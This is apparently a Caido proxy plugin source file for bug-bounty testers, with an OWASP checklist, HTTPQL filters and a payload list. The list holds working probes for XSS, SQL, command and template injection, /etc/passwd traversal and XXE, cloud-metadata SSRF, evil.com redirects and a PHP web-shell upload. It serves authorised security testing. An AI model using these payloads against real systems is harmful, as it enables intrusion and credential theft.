/*
 * BugHunter Toolkit — Caido frontend plugin
 * ------------------------------------------
 * Adds a "BugHunter" page to the Caido sidebar with three tabs:
 *   1. Payloads     — curated, copy-ready payloads grouped by vuln class
 *   2. Methodology  — an OWASP-Top-10 testing checklist you can tick off
 *   3. HTTPQL       — a cheat-sheet of HTTPQL filters for the proxy history
 *
 * This plugin is 100% self-contained (no backend, no network) so it works
 * offline inside Caido. The FULL payload library + vuln explainers live in
 * the repo (/payloads, /vulnerabilities) and the companion website.
 *
 * Caido loads this file as an ES module and calls the exported init(sdk).
 * Docs: https://developer.caido.io/plugins/reference/sdks/frontend/
 *
 * To edit: each payload group is just an object in PAYLOADS below — add a
 * category or a line and reinstall. Styles are injected by injectStyles().
 */

// ---------------------------------------------------------------------------
// DATA: curated payloads. Lines starting with "# " render as dim comments.
// Kept deliberately compact; the repo holds the exhaustive lists.
// ---------------------------------------------------------------------------
const PAYLOADS = {
  "XSS (Cross-Site Scripting)": [
    "# Basic reflection probes",
    "<script>alert(document.domain)</script>",
    "\"><script>alert(document.domain)</script>",
    "'><img src=x onerror=alert(document.domain)>",
    "<svg/onload=alert(document.domain)>",
    "# Attribute / event-handler breakouts",
    "\" autofocus onfocus=alert(document.domain) x=\"",
    "javascript:alert(document.domain)",
    "# Polyglot (fires in many contexts at once)",
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
    "# DOM-sink test values",
    "#<img src=x onerror=alert(1)>",
    "?q=<img src=x onerror=alert(1)>"
  ],
  "SQL Injection": [
    "# Auth-bypass (login forms)",
    "' OR '1'='1'-- -",
    "admin'-- -",
    "\" OR \"\"=\"",
    "# Error-based detection",
    "'",
    "')",
    "' AND 1=CONVERT(int,@@version)-- -",
    "# UNION (adjust column count)",
    "' UNION SELECT NULL-- -",
    "' UNION SELECT NULL,NULL,NULL-- -",
    "# Boolean / time-based blind",
    "' AND 1=1-- -",
    "' AND 1=2-- -",
    "'; WAITFOR DELAY '0:0:5'-- -",
    "' AND SLEEP(5)-- -"
  ],
  "Command Injection": [
    "# Separators — append to a param you control",
    "; id",
    "| id",
    "|| id",
    "& whoami",
    "`id`",
    "$(id)",
    "# Time-based (blind) — confirm with a delay",
    "; sleep 5",
    "| ping -c 5 127.0.0.1",
    "$(sleep 5)"
  ],
  "Path Traversal / LFI": [
    "../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "/etc/passwd%00",
    "..\\..\\..\\windows\\win.ini",
    "php://filter/convert.base64-encode/resource=index.php"
  ],
  "SSRF (Server-Side Request Forgery)": [
    "http://127.0.0.1/",
    "http://localhost:80/",
    "# Cloud metadata endpoints",
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "# Bypasses",
    "http://127.1/",
    "http://0x7f000001/",
    "http://[::1]/",
    "http://localhost#@evil.com/"
  ],
  "SSTI (Template Injection)": [
    "# Detection — a reflected '49' means {{7*7}} evaluated",
    "{{7*7}}",
    "${7*7}",
    "<%= 7*7 %>",
    "#{7*7}",
    "# Engine fingerprint / RCE probes",
    "{{7*'7'}}",
    "${{7*7}}",
    "{{config}}",
    "{{''.__class__.__mro__[1].__subclasses__()}}"
  ],
  "XXE (XML External Entity)": [
    "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
    "<!DOCTYPE r [<!ENTITY x SYSTEM \"http://COLLAB/xxe\">]>",
    "<!DOCTYPE r [<!ENTITY % p SYSTEM \"http://COLLAB/evil.dtd\">%p;]>"
  ],
  "Open Redirect": [
    "//evil.com",
    "https://evil.com",
    "/\\evil.com",
    "https:evil.com",
    "//evil.com/%2f..",
    "https://trusted.com@evil.com"
  ],
  "NoSQL Injection": [
    "# JSON body operators",
    "{\"$gt\": \"\"}",
    "{\"$ne\": null}",
    "{\"username\": {\"$ne\": null}, \"password\": {\"$ne\": null}}",
    "# Query-string style",
    "username[$ne]=1&password[$ne]=1"
  ],
  "CRLF / Header Injection": [
    "%0d%0aSet-Cookie:injected=1",
    "%0d%0aLocation:https://evil.com",
    "%E5%98%8D%E5%98%8ASet-Cookie:injected=1"
  ],
  "GraphQL": [
    "# Introspection — dump the whole schema",
    "{\"query\":\"{__schema{types{name,fields{name}}}}\"}",
    "# Alias batching — brute force / rate-limit bypass",
    "{\"query\":\"{a:user(id:1){name} b:user(id:2){name}}\"}",
    "# IDOR via object id",
    "{\"query\":\"{user(id:2){email,passwordHash}}\"}",
    "# Injection inside an argument",
    "{\"query\":\"{user(id:\\\"1 OR 1=1\\\"){name}}\"}"
  ],
  "Prototype Pollution": [
    "# Query-string (client-side)",
    "?__proto__[isAdmin]=true",
    "?constructor[prototype][isAdmin]=true",
    "# JSON body (server-side merge sinks)",
    "{\"__proto__\":{\"isAdmin\":true}}",
    "{\"constructor\":{\"prototype\":{\"isAdmin\":true}}}"
  ],
  "File Upload": [
    "# Extension / filter bypasses",
    "shell.php.jpg",
    "shell.pHp",
    "shell.php%00.jpg",
    "shell.phtml",
    "# GIF-prefixed PHP polyglot",
    "GIF89a;<?php system($_GET['c']); ?>",
    "# SVG stored XSS",
    "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=alert(document.domain)/>"
  ],
  "Mass Assignment": [
    "# Add these fields to JSON/form bodies",
    "\"role\":\"admin\"",
    "\"isAdmin\":true",
    "\"verified\":true",
    "\"balance\":999999",
    "\"user_id\":1"
  ],
  "Header Attacks": [
    "# Host-header injection (reset poisoning, routing)",
    "Host: evil.com",
    "X-Forwarded-Host: evil.com",
    "# Spoof source IP / reach internal",
    "X-Forwarded-For: 127.0.0.1",
    "X-Original-URL: /admin",
    "# Method override",
    "X-HTTP-Method-Override: PUT"
  ]
};

// ---------------------------------------------------------------------------
// DATA: methodology checklist. One array per phase; each item is a step.
// ---------------------------------------------------------------------------
const METHODOLOGY = {
  "Recon & Mapping": [
    "Define scope & save it in Caido Scope (never test out-of-scope)",
    "Spider the app; browse every feature with the proxy on",
    "Enumerate subdomains, endpoints, JS files, hidden params",
    "Note the tech stack (headers, cookies, error pages, favicons)"
  ],
  "A01 Broken Access Control": [
    "Swap IDs / UUIDs to reach other users' objects (IDOR)",
    "Replay privileged requests as a low-priv / no-auth user",
    "Force-browse admin paths; try method override (GET→PUT/DELETE)",
    "Tamper with role/flag params in body, cookies, JWT claims"
  ],
  "A02 Cryptographic Failures": [
    "Check TLS, HSTS, and that secrets aren't sent in URLs",
    "Look for sensitive data in responses / storage / JWTs",
    "Test JWT: alg=none, weak secret, key confusion (RS→HS)"
  ],
  "A03 Injection": [
    "Fuzz every param for SQLi (error, boolean, time)",
    "Test command injection on anything that touches the OS",
    "Test SSTI where input is reflected into a template",
    "Test XSS in every sink: HTML, attribute, JS, URL, DOM"
  ],
  "A04 / A05 Design & Misconfig": [
    "Test business logic: price/quantity/step-skipping abuse",
    "Check security headers, directory listing, default creds",
    "Hunt exposed files: .git, .env, backups, swagger, actuator"
  ],
  "A07 Auth Failures": [
    "Test password reset, MFA bypass, session fixation",
    "Check rate-limiting on login / OTP / reset",
    "Test for username enumeration and weak lockout"
  ],
  "A10 SSRF & Server-Side": [
    "Test every URL/fetch param against localhost & 169.254.169.254",
    "Use an OOB collaborator for blind SSRF / XXE / RCE",
    "Check for open redirects that chain into SSRF/OAuth theft"
  ]
};

// ---------------------------------------------------------------------------
// DATA: HTTPQL cheat-sheet. Each row = [query, what it finds].
// ---------------------------------------------------------------------------
const HTTPQL = [
  ["resp.code.gte:500", "Server errors — often where bugs hide"],
  ["req.method.eq:\"POST\"", "All POST requests (state-changing)"],
  ["req.ext.eq:\".js\"", "JavaScript files (find DOM sinks, endpoints)"],
  ["resp.raw.cont:\"SQL syntax\"", "Reflected SQL error signatures"],
  ["resp.raw.cont:\"stack trace\"", "Leaked stack traces / debug output"],
  ["req.query.cont:\"redirect\"", "Params that smell like open-redirects"],
  ["req.raw.cont:\"Authorization\"", "Requests carrying auth tokens"],
  ["resp.raw.regex:\"AKIA[0-9A-Z]{16}\"", "Possible AWS access keys in responses"],
  ["req.host.cont:\"api\"", "API traffic"],
  ["preset:\"In Scope\"", "Limit to your defined scope"]
];

// ---------------------------------------------------------------------------
// STYLES: injected once so the plugin needs no manifest style entry.
// ---------------------------------------------------------------------------
function injectStyles() {
  if (document.getElementById("bughunter-styles")) return;
  const el = document.createElement("style");
  el.id = "bughunter-styles";
  el.textContent = `
    .bh-wrap{padding:16px;max-width:1100px;margin:0 auto;font-size:13px;}
    .bh-tabs{display:flex;gap:8px;margin-bottom:16px;border-bottom:1px solid var(--c-border,#2a2a35);}
    .bh-tab{padding:8px 14px;cursor:pointer;border:none;background:none;color:var(--c-fg-subtle,#9aa);border-bottom:2px solid transparent;font-size:13px;}
    .bh-tab.active{color:var(--c-fg,#e8e8ef);border-bottom-color:var(--c-primary,#6ee7b7);font-weight:600;}
    .bh-panel{display:none;} .bh-panel.active{display:block;}
    .bh-group{margin-bottom:18px;border:1px solid var(--c-border,#2a2a35);border-radius:8px;overflow:hidden;}
    .bh-ghead{display:flex;justify-content:space-between;align-items:center;padding:8px 12px;background:var(--c-bg-subtle,#1b1b22);font-weight:600;}
    .bh-copy{cursor:pointer;border:1px solid var(--c-border,#2a2a35);background:none;color:var(--c-fg-subtle,#9aa);border-radius:5px;padding:3px 9px;font-size:12px;}
    .bh-copy:hover{color:var(--c-fg,#e8e8ef);}
    .bh-lines{margin:0;padding:10px 12px;white-space:pre-wrap;word-break:break-all;font-family:ui-monospace,Menlo,monospace;line-height:1.5;}
    .bh-c{color:var(--c-fg-subtle,#6b7280);} /* comment line */
    .bh-check{display:flex;gap:8px;align-items:flex-start;padding:5px 0;}
    .bh-check input{margin-top:2px;}
    .bh-h{margin:14px 0 6px;color:var(--c-primary,#6ee7b7);font-size:13px;}
    table.bh-q{width:100%;border-collapse:collapse;}
    table.bh-q td{border-bottom:1px solid var(--c-border,#2a2a35);padding:7px 8px;vertical-align:top;}
    table.bh-q td:first-child{font-family:ui-monospace,Menlo,monospace;color:var(--c-primary,#6ee7b7);white-space:nowrap;}
    .bh-note{color:var(--c-fg-subtle,#9aa);margin-bottom:14px;}
  `;
  document.head.appendChild(el);
}

// Small helper: copy text to clipboard with a brief button flash.
function copyText(text, btn) {
  navigator.clipboard.writeText(text).then(() => {
    const old = btn.textContent;
    btn.textContent = "Copied!";
    setTimeout(() => (btn.textContent = old), 1200);
  });
}

// Escape user-facing strings before inserting as text (defensive).
function esc(s) {
  return String(s).replace(/[&<>"]/g, (c) =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c]));
}

// Build the Payloads tab.
function buildPayloads() {
  const panel = document.createElement("div");
  panel.className = "bh-panel active";
  const note = document.createElement("p");
  note.className = "bh-note";
  note.textContent = "Copy-ready probes. Only test targets you are authorised to test. Full lists live in /payloads and the website.";
  panel.appendChild(note);

  for (const [cat, lines] of Object.entries(PAYLOADS)) {
    const group = document.createElement("div");
    group.className = "bh-group";
    // header with a "copy all non-comment lines" button
    const head = document.createElement("div");
    head.className = "bh-ghead";
    const title = document.createElement("span");
    title.textContent = cat;
    const copyBtn = document.createElement("button");
    copyBtn.className = "bh-copy";
    copyBtn.textContent = "Copy all";
    const payloadsOnly = lines.filter((l) => !l.startsWith("# ")).join("\n");
    copyBtn.addEventListener("click", () => copyText(payloadsOnly, copyBtn));
    head.appendChild(title);
    head.appendChild(copyBtn);
    group.appendChild(head);
    // body: render each line, dimming comments
    const body = document.createElement("div");
    body.className = "bh-lines";
    body.innerHTML = lines
      .map((l) => (l.startsWith("# ")
        ? `<span class="bh-c">${esc(l.slice(2))}</span>`
        : esc(l)))
      .join("\n");
    group.appendChild(body);
    panel.appendChild(group);
  }
  return panel;
}

// Build the Methodology tab (checkboxes persist for the session via memory).
function buildMethodology() {
  const panel = document.createElement("div");
  panel.className = "bh-panel";
  const note = document.createElement("p");
  note.className = "bh-note";
  note.textContent = "A quick OWASP-oriented pass. Tick items as you clear them. Deep write-ups per class are in /vulnerabilities.";
  panel.appendChild(note);

  for (const [phase, steps] of Object.entries(METHODOLOGY)) {
    const h = document.createElement("div");
    h.className = "bh-h";
    h.textContent = phase;
    panel.appendChild(h);
    for (const step of steps) {
      const row = document.createElement("label");
      row.className = "bh-check";
      const cb = document.createElement("input");
      cb.type = "checkbox";
      const span = document.createElement("span");
      span.textContent = step;
      row.appendChild(cb);
      row.appendChild(span);
      panel.appendChild(row);
    }
  }
  return panel;
}

// Build the HTTPQL tab.
function buildHttpql() {
  const panel = document.createElement("div");
  panel.className = "bh-panel";
  const note = document.createElement("p");
  note.className = "bh-note";
  note.textContent = "Paste these into the HTTP History filter bar to surface interesting traffic fast.";
  panel.appendChild(note);

  const table = document.createElement("table");
  table.className = "bh-q";
  for (const [q, desc] of HTTPQL) {
    const tr = document.createElement("tr");
    const tdq = document.createElement("td");
    tdq.textContent = q;
    const tdd = document.createElement("td");
    tdd.textContent = desc;
    tr.appendChild(tdq);
    tr.appendChild(tdd);
    table.appendChild(tr);
  }
  panel.appendChild(table);
  return panel;
}

// ---------------------------------------------------------------------------
// ENTRYPOINT: Caido calls init(sdk) when the plugin loads.
// ---------------------------------------------------------------------------
export function init(sdk) {
  injectStyles();

  // Root element that becomes the page body.
  const root = document.createElement("div");
  root.className = "bh-wrap";

  // Tab bar
  const tabs = document.createElement("div");
  tabs.className = "bh-tabs";
  const panels = {
    Payloads: buildPayloads(),
    Methodology: buildMethodology(),
    HTTPQL: buildHttpql()
  };
  const tabBtns = {};
  for (const name of Object.keys(panels)) {
    const btn = document.createElement("button");
    btn.className = "bh-tab" + (name === "Payloads" ? " active" : "");
    btn.textContent = name;
    btn.addEventListener("click", () => {
      // toggle active state across tabs + panels
      Object.values(tabBtns).forEach((b) => b.classList.remove("active"));
      Object.values(panels).forEach((p) => p.classList.remove("active"));
      btn.classList.add("active");
      panels[name].classList.add("active");
    });
    tabBtns[name] = btn;
    tabs.appendChild(btn);
  }

  root.appendChild(tabs);
  Object.values(panels).forEach((p) => root.appendChild(p));

  // Register the page and a sidebar entry that routes to it.
  sdk.navigation.addPage("/bughunter", { body: root });
  sdk.sidebar.registerItem("BugHunter", "/bughunter", { icon: "fas fa-bug" });
}
